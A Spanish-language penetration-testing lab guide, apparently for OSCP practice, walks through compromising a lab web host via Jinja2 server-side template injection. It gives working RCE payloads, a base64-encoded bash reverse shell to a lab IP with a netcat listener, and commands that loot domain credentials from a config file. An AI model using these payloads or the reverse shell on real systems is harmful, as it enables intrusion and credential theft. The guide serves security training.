# Guía 02 · Ataques web — SSTI y foothold

Aquí consigues tu **primer acceso** a la red comprometiendo `web01` mediante **Server-Side Template Injection (SSTI)**. Trabaja desde tu Kali.

---

## ¿Qué es SSTI?

Cuando una aplicación inserta entrada del usuario **directamente dentro de una plantilla** que luego se renderiza en el servidor (Jinja2, Twig, Freemarker…), el atacante puede inyectar **sintaxis de plantilla** que el motor evalúa. En Jinja2 (Python/Flask) esto lleva a **ejecución de código**.

La app "Acme Cards" hace exactamente eso: mete tu `name` en la plantilla que renderiza tu tarjeta.

---

## 1. Detección

La prueba universal es una operación matemática entre delimitadores:

```bash
curl -s -G http://10.10.20.10/card --data-urlencode 'name={{7*7}}'
```
Si en la respuesta aparece **`49`** (y no `{{7*7}}`), hay SSTI. Delimitadores según el motor:
| Payload | Motor probable |
|---------|----------------|
| `{{7*7}}` → 49 | Jinja2 / Twig |
| `${7*7}` → 49 | Freemarker / otros |
| `#{7*7}` | Ruby |
| `<%= 7*7 %>` | ERB |

Aquí es **Jinja2**.

---

## 2. De SSTI a RCE (Jinja2)

Jinja2 corre en Python. El objetivo es llegar al módulo `os` para ejecutar comandos. Payload fiable:

```bash
curl -s -G http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('id').read()}}"
```
Devuelve `uid=1000(webdev)...` → **RCE como `webdev`**.

Otros "gadgets" clásicos de Jinja2 (útiles si uno está filtrado):
```jinja
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   (enumerar clases -> subprocess.Popen)
```

### 🏁 FLAG-WEB01-USER
```bash
curl -s -G http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('cat /home/webdev/flag_user.txt').read()}}"
```
→ `FLAG-WEB01-USER{...}`

---

## 3. De RCE a shell interactiva

Un `popen` es incómodo. Consigue una **reverse shell**.

### Listener en tu Kali
```bash
nc -lvnp 4444
```

### Lanza la reverse shell vía SSTI
Codifica el comando en base64 para evitar problemas de comillas:
```bash
CMD='bash -i >& /dev/tcp/10.10.20.5/4444 0>&1'
B64=$(echo -n "$CMD" | base64 -w0)
curl -s -G http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('echo $B64 | base64 -d | bash').read()}}"
```

En tu listener aparece la shell como `webdev`. **Estabilízala**:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z ; stty raw -echo; fg ; export TERM=xterm
```

---

## 4. Loot inicial y descubrimiento de la red interna

Ya dentro, **enumera y saquea**:
```bash
id ; hostname ; ip addr           # ¡web01 tiene una 2ª interfaz 172.16.50.100! -> red interna
cat /opt/webapp/config/domain.env # credenciales de dominio (svc_web) y DC_IP
```
`domain.env` filtra:
```
DOMAIN=CORP.LOCAL
DC_IP=172.16.50.10
BIND_USER=svc_web
BIND_PASS=Webpass123!
```
Guarda esas credenciales: son tu **entrada al dominio** una vez pivotes.

> 💡 Ver una interfaz `172.16.50.100` en web01 es la señal de que hay una **red corporativa interna** detrás. Ese es el objetivo de la [Guía 04 · Pivoting](04-pivoting-tunneling.md).

---

## Otros ataques web a dominar para la OSCP

Aunque web01 cae por SSTI, ten presente el catálogo (aparecen en el examen):
- **LFI/RFI**, path traversal, log poisoning → RCE.
- **File upload** sin validar (webshell).
- **SQLi** (manual y con sqlmap).
- **Command injection**.
- **Deserialización** insegura.
- Credenciales por defecto / paneles expuestos (`/admin`, `.git/`, backups).

➡️ Ya tienes foothold como `webdev`. Ahora escala a **root**: [Guía 03 · PrivEsc Linux](03-privesc-linux.md).
